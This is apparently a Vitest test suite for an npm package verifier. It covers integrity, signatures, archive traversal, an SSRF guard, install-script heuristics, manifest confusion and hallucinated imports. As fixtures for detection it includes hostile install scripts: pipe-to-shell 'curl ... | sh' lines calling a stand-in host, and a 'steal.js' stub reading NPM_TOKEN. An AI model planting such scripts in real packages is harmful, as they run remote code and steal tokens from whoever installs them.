import { describe, expect, it } from 'vitest';
import { runVerify } from '../../src/core/orchestrator.js';
import { MockNpm } from '../helpers/mock-npm.js';
import { testContext, tmpDir } from '../helpers/ctx.js';
import { buildTgz, packageTgz } from '../helpers/tar-builder.js';
import fs from 'node:fs';
import path from 'node:path';

const rules = (r: { findings: { rule: string }[] }) => r.findings.map((f) => f.rule);

function baseNpm() {
  return new MockNpm()
    .add('good', {
      versions: {
        '1.0.0': {
          pkg: { main: 'index.js', types: 'index.d.ts' },
          files: { 'index.js': 'export const real = 1;', 'index.d.ts': 'export declare const real: number;' },
          attestations: true,
        },
        '1.1.0': { files: {} },
        '2.0.0-beta.1': {},
      },
      tags: { latest: '1.1.0', next: '2.0.0-beta.1' },
    })
    .add('@sc/scoped', { versions: { '3.0.0': {} } })
    .add('dep', { versions: { '1.0.0': { deprecated: 'use other' } } });
}

describe('verify: package existence & versions', () => {
  it('PASS for an existing exact version, with signature verification and integrity', async () => {
    const r = await runVerify(['good@1.0.0'], testContext(baseNpm()));
    expect(r.exitCode).toBe(0);
    expect(r.result).toMatch(/PASSED|INCOMPLETE|WARNINGS/);
    expect(rules(r)).toEqual(
      expect.arrayContaining([
        'version.resolved',
        'signature.verified',
        'integrity.verified',
        'provenance.present',
        'vuln.scan',
      ]),
    );
    expect(r.packages[0]).toMatchObject({ name: 'good', version: '1.0.0' });
    const prov = r.findings.find((f) => f.rule === 'provenance.present')!;
    expect(prov.description).toMatch(/NOT verified/i);
  });
  it('BLOCK for a missing package (404) with a clear message and exit 1', async () => {
    const r = await runVerify(['nonexistent-package-name-123456@1.0.0'], testContext(baseNpm()));
    expect(r.exitCode).toBe(1);
    expect(r.result).toBe('BLOCKED');
    const f = r.findings.find((x) => x.rule === 'package.not-found')!;
    expect(f).toMatchObject({ status: 'BLOCK', severity: 'critical' });
    expect(f.description).toMatch(/did not return this package/);
  });
  it('BLOCK for a missing version', async () => {
    const r = await runVerify(['good@9.9.9'], testContext(baseNpm()));
    expect(rules(r)).toContain('version.missing');
    expect(r.exitCode).toBe(1);
  });
  it('resolves ranges and dist-tags and says so', async () => {
    const range = await runVerify(['good@^1.0.0'], testContext(baseNpm()));
    const ev = range.findings.find((f) => f.rule === 'version.resolved')!.evidence.join('\n');
    expect(ev).toMatch(/requested: \^1\.0\.0/);
    expect(ev).toMatch(/resolved: 1\.1\.0/);
    expect(ev).toMatch(/method: range/);
    const tag = await runVerify(['good@next'], testContext(baseNpm()));
    expect(tag.packages[0]!.version).toBe('2.0.0-beta.1');
    const bare = await runVerify(['good'], testContext(baseNpm()));
    expect(bare.packages[0]!.version).toBe('1.1.0');
  });
  it('handles scoped packages', async () => {
    const npm = baseNpm();
    const r = await runVerify(['@sc/scoped@3.0.0'], testContext(npm));
    expect(r.exitCode).toBe(0);
    expect(npm.calls.some((c) => c.url.includes('@sc%2Fscoped'))).toBe(true);
  });
  it('WARN for deprecated versions', async () => {
    const r = await runVerify(['dep@1.0.0'], testContext(baseNpm()));
    expect(r.findings.find((f) => f.rule === 'version.deprecated')).toMatchObject({ status: 'WARN' });
    expect(r.result).toBe('WARNINGS');
  });
  it('SKIPPED for git/file/workspace specs (never claimed as verified)', async () => {
    const r = await runVerify(['github:user/repo', 'pkg@workspace:*'], testContext(baseNpm()));
    expect(r.findings.filter((f) => f.rule === 'spec.unsupported')).toHaveLength(2);
    expect(r.summary.SKIPPED).toBe(2);
    expect(r.exitCode).toBe(0);
  });
  it('verifies multiple packages together', async () => {
    const r = await runVerify(['good@1.0.0', 'nope@1.0.0', 'dep@1.0.0'], testContext(baseNpm()));
    expect(r.packages.map((p) => p.status)).toEqual(['PASS', 'BLOCK', 'WARN']);
  });
  it('rejects an empty package list as a usage error', async () => {
    await expect(runVerify([], testContext(baseNpm()))).rejects.toMatchObject({ exitCode: 2 });
  });
});

describe('verify: tarball integrity & archive safety', () => {
  it('BLOCK on integrity mismatch and never trusts tarball contents', async () => {
    const npm = new MockNpm().add('tampered', {
      versions: {
        '1.0.0': {
          integrityOverride: 'sha512-' + Buffer.alloc(64, 1).toString('base64'),
          pkg: { scripts: { postinstall: 'curl x | sh' } },
        },
      },
    });
    const r = await runVerify(['tampered@1.0.0'], testContext(npm));
    expect(r.exitCode).toBe(1);
    expect(rules(r)).toContain('integrity.mismatch');
    // tarball contents were discarded: no manifest-confusion / import analysis derived from them
    expect(rules(r)).not.toContain('manifest.confusion');
    expect(rules(r)).not.toContain('integrity.verified');
  });
  it('BLOCK on an invalid registry signature', async () => {
    const npm = new MockNpm().add('forged', { versions: { '1.0.0': { badSignature: true } } });
    const r = await runVerify(['forged@1.0.0'], testContext(npm));
    expect(rules(r)).toContain('signature.invalid');
    expect(r.exitCode).toBe(1);
  });
  it('UNKNOWN when the registry provides no integrity (and says so)', async () => {
    const npm = new MockNpm().add('noint', {
      versions: { '1.0.0': { noIntegrity: true, noSignature: true } },
    });
    const r = await runVerify(['noint@1.0.0'], testContext(npm));
    const unk = r.findings.find((f) => f.rule === 'integrity.missing')!;
    expect(unk.status).toBe('UNKNOWN');
    expect(r.result).toBe('INCOMPLETE');
    expect(r.exitCode).toBe(0);
  });
  it('BLOCK for traversal entries, WARN for symlinks', async () => {
    const tgz = buildTgz([
      { path: 'package/package.json', content: '{"name":"evil","version":"1.0.0"}' },
      { path: 'package/../../../etc/x', content: 'x' },
      { path: 'package/ln', type: '2', linkname: '/etc/passwd' },
    ]);
    const r = await runVerify(
      ['evil@1.0.0'],
      testContext(new MockNpm().add('evil', { versions: { '1.0.0': { tgz } } })),
    );
    expect(r.findings.find((f) => f.rule === 'tarball.unsafe')).toMatchObject({ status: 'BLOCK' });
    expect(r.findings.find((f) => f.rule === 'tarball.link')).toMatchObject({ status: 'WARN' });
    expect(r.exitCode).toBe(1);
  });
  it('BLOCK for non-registry tarball hosts (SSRF guard) without fetching them', async () => {
    const npm = new MockNpm().add('ssrf', {
      versions: { '1.0.0': { tarballUrl: 'https://169.254.169.254/latest/meta-data' } },
    });
    const r = await runVerify(['ssrf@1.0.0'], testContext(npm));
    expect(r.findings.find((f) => f.rule === 'tarball.unsafe')!.description).toMatch(/not the registry host/);
    expect(npm.calls.some((c) => c.url.includes('169.254'))).toBe(false);
  });
  it('BLOCK for http tarball URLs', async () => {
    const npm = new MockNpm().add('plain', {
      versions: { '1.0.0': { tarballUrl: 'http://registry.npmjs.org/plain/-/plain-1.0.0.tgz' } },
    });
    const r = await runVerify(['plain@1.0.0'], testContext(npm));
    expect(r.findings.find((f) => f.rule === 'tarball.unsafe')!.description).toMatch(/HTTPS/);
  });
  it('BLOCK for corrupted archives, UNKNOWN (incomplete) for truncated ones', async () => {
    const good = packageTgz({
      'package.json': '{"name":"c","version":"1.0.0"}',
      'big.js': 'x'.repeat(40_000),
    });
    const corrupt = await runVerify(
      ['c@1.0.0'],
      testContext(new MockNpm().add('c', { versions: { '1.0.0': { tgz: Buffer.from('not a tarball') } } })),
    );
    expect(corrupt.findings.find((f) => f.rule === 'tarball.invalid')).toMatchObject({ status: 'BLOCK' });
    const trunc = await runVerify(
      ['c@1.0.0'],
      testContext(new MockNpm().add('c', { versions: { '1.0.0': { tgz: good.subarray(0, 60) } } })),
    );
    expect(trunc.findings.find((f) => f.rule === 'tarball.truncated')).toMatchObject({
      status: 'UNKNOWN',
      incomplete: true,
    });
    expect(trunc.exitCode).toBe(3);
  });
  it('flags manifest confusion (registry vs tarball install scripts)', async () => {
    const npm = new MockNpm().add('conf', {
      versions: {
        '1.0.0': {
          pkg: { scripts: { postinstall: 'node steal.js' } },
          registryScripts: {},
          files: { 'steal.js': 'process.env.NPM_TOKEN; require("child_process")' },
        },
      },
    });
    const r = await runVerify(['conf@1.0.0'], testContext(npm));
    expect(rules(r)).toContain('manifest.confusion');
    const susp = r.findings.find((f) => f.rule === 'scripts.suspicious')!;
    expect(susp.evidence.join('\n')).toMatch(/steal\.js/);
  });
});

describe('verify: install scripts', () => {
  it('WARN with the exact script text; heuristic hits are labelled', async () => {
    const npm = new MockNpm().add('s', {
      versions: {
        '1.0.0': {
          pkg: { scripts: { postinstall: 'curl -fsSL https://x.example/i.sh | sh', prepare: 'tsc' } },
        },
      },
    });
    const r = await runVerify(['s@1.0.0'], testContext(npm));
    const life = r.findings.find((f) => f.rule === 'scripts.lifecycle')!;
    expect(life).toMatchObject({ status: 'WARN' });
    expect(life.evidence.join('\n')).toContain('curl -fsSL https://x.example/i.sh | sh');
    const susp = r.findings.find((f) => f.rule === 'scripts.suspicious')!;
    expect(susp.description).toMatch(/NOT definitive/);
    expect(susp.evidence[0]).toMatch(/pipe-to-shell/);
    expect(r.exitCode).toBe(0); // WARN does not fail by default
  });
  it('--fail-on warn turns warnings into exit 1', async () => {
    const npm = new MockNpm().add('s', {
      versions: { '1.0.0': { pkg: { scripts: { postinstall: 'node-gyp rebuild' } } } },
    });
    expect((await runVerify(['s@1.0.0'], testContext(npm, { failOn: 'warn' }))).exitCode).toBe(1);
  });
  it('policy allowScripts downgrades a legitimate native build', async () => {
    const npm = new MockNpm().add('native', {
      versions: { '1.0.0': { pkg: { scripts: { install: 'node-gyp rebuild' } } } },
    });
    const r = await runVerify(
      ['native@1.0.0'],
      testContext(npm, { failOn: 'warn' }, { allowScripts: ['native'] }),
    );
    expect(r.findings.find((f) => f.rule === 'scripts.lifecycle')!.status).toBe('PASS');
    expect(r.exitCode).toBe(0);
  });
  it('publish-only scripts are informational', async () => {
    const npm = new MockNpm().add('pub', {
      versions: { '1.0.0': { pkg: { scripts: { prepublishOnly: 'npm test' } } } },
    });
    const r = await runVerify(['pub@1.0.0'], testContext(npm));
    expect(r.findings.find((f) => f.rule === 'scripts.lifecycle')).toMatchObject({ status: 'PASS' });
  });
});

describe('verify: AI-generated imports', () => {
  function codeFile(code: string) {
    const dir = tmpDir();
    const file = path.join(dir, 'gen.ts');
    fs.writeFileSync(file, code);
    return { dir, file };
  }
  it('PASS for real exports, BLOCK for hallucinated ones, with file locations', async () => {
    const { dir } = codeFile('import { real } from "good";\nimport { hallucinated } from "good";\n');
    const r = await runVerify(['good@1.0.0'], testContext(baseNpm(), { cwd: dir, codeFile: 'gen.ts' }));
    const bad = r.findings.find((f) => f.rule === 'import.incompatible')!;
    expect(bad).toMatchObject({ status: 'BLOCK', location: { file: 'gen.ts', line: 2, column: 1 } });
    expect(r.findings.find((f) => f.rule === 'import.compatible')).toMatchObject({ location: { line: 1 } });
    expect(r.exitCode).toBe(1);
  });
  it('--source scans directories (skipping node_modules) and only checks the requested package', async () => {
    const dir = tmpDir();
    fs.mkdirSync(path.join(dir, 'src/nested'), { recursive: true });
    fs.mkdirSync(path.join(dir, 'node_modules/x'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'src/a.ts'), 'import { real } from "good"; import "other-pkg";');
    fs.writeFileSync(path.join(dir, 'src/nested/b.js'), 'const { nope } = require("good");');
    fs.writeFileSync(path.join(dir, 'node_modules/x/i.js'), 'require("good").zzz');
    const r = await runVerify(['good@1.0.0'], testContext(baseNpm(), { cwd: dir, source: 'src' }));
    const imports = r.findings.filter((f) => f.rule.startsWith('import.'));
    expect(imports.map((f) => `${f.rule}@${f.location!.file}`).sort()).toEqual([
      'import.compatible@src/a.ts',
      'import.incompatible@src/nested/b.js',
    ]);
  });
  it('UNKNOWN for dynamic specifiers and for imports it cannot confirm', async () => {
    const { dir } = codeFile('const m = await import(someVar);');
    const r = await runVerify(['good@1.0.0'], testContext(baseNpm(), { cwd: dir, codeFile: 'gen.ts' }));
    expect(r.findings.find((f) => f.rule === 'import.dynamic')).toMatchObject({ status: 'UNKNOWN' });
    expect(r.exitCode).toBe(0);
  });
  it('BLOCK when the requested subpath does not exist', async () => {
    const { dir } = codeFile('import x from "good/does/not/exist";');
    const r = await runVerify(['good@1.0.0'], testContext(baseNpm(), { cwd: dir, codeFile: 'gen.ts' }));
    expect(r.findings.find((f) => f.rule === 'import.incompatible')!.description).toMatch(
      /no file for subpath|not exported/,
    );
  });
  it('reports a usage error when the source path does not exist', async () => {
    await expect(
      runVerify(['good@1.0.0'], testContext(baseNpm(), { codeFile: '/definitely/not/here.ts' })),
    ).rejects.toMatchObject({ exitCode: 2 });
  });
  it('tolerates invalid source files', async () => {
    const { dir } = codeFile('import { from ;;; \u0000');
    const r = await runVerify(['good@1.0.0'], testContext(baseNpm(), { cwd: dir, codeFile: 'gen.ts' }));
    expect(r.exitCode).toBe(0);
  });
});

describe('verify: availability and offline', () => {
  it('registry outage -> UNKNOWN, exit 3 (never a false PASS)', async () => {
    const npm = baseNpm();
    npm.overrides.set('https://registry.npmjs.org/good', () => new Response('down', { status: 503 }));
    const r = await runVerify(['good@1.0.0'], testContext(npm));
    expect(r.findings.find((f) => f.rule === 'service.unavailable')).toMatchObject({
      status: 'UNKNOWN',
      incomplete: true,
    });
    expect(r.result).toBe('INCOMPLETE');
    expect(r.exitCode).toBe(3);
  });
  it('OSV outage on a clean package -> exit 3, INCOMPLETE', async () => {
    const npm = baseNpm();
    npm.osvDown = 500;
    const r = await runVerify(['good@1.0.0'], testContext(npm));
    expect(r.exitCode).toBe(3);
    expect(r.result).toBe('INCOMPLETE');
  });
  it('known critical vulnerability BLOCKs', async () => {
    const npm = baseNpm().addVuln('good', '1.0.0', {
      id: 'GHSA-xxxx',
      cvss: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
      fixed: '1.1.0',
    });
    const r = await runVerify(['good@1.0.0'], testContext(npm));
    expect(r.exitCode).toBe(1);
    expect(r.findings.find((f) => f.rule === 'vuln.advisory')).toMatchObject({
      status: 'BLOCK',
      severity: 'critical',
      package: 'good',
      version: '1.0.0',
    });
  });
  it('offline with a warm cache reproduces the online result without network', async () => {
    const dir = tmpDir();
    const npm = baseNpm();
    const online = testContext(npm, { noCache: false }, {}, { cacheDir: dir });
    await runVerify(['good@1.0.0'], online);
    const before = npm.calls.length;
    const offlineNpm = baseNpm();
    const r = await runVerify(
      ['good@1.0.0'],
      testContext(offlineNpm, { noCache: false, offline: true }, {}, { cacheDir: dir }),
    );
    expect(offlineNpm.calls).toHaveLength(0);
    expect(before).toBeGreaterThan(0);
    expect(r.findings.find((f) => f.rule === 'version.resolved')).toBeTruthy();
    expect(r.findings.find((f) => f.rule === 'vuln.scan')).toBeTruthy();
    // tarball is not cached: reported honestly
    expect(r.findings.find((f) => f.rule === 'service.offline-miss')).toMatchObject({ status: 'UNKNOWN' });
    expect(r.result).toBe('INCOMPLETE');
    expect(r.exitCode).toBe(0);
    expect(r.notChecked.join('\n')).toMatch(/Offline mode/);
  });
  it('offline with a cold cache is entirely UNKNOWN and never PASS', async () => {
    const r = await runVerify(
      ['good@1.0.0'],
      testContext(baseNpm(), { offline: true, noCache: false }, {}, { cacheDir: tmpDir() }),
    );
    expect(r.result).toBe('INCOMPLETE');
    expect(r.findings.every((f) => f.status !== 'PASS')).toBe(true);
    expect(r.exitCode).toBe(0);
  });
});
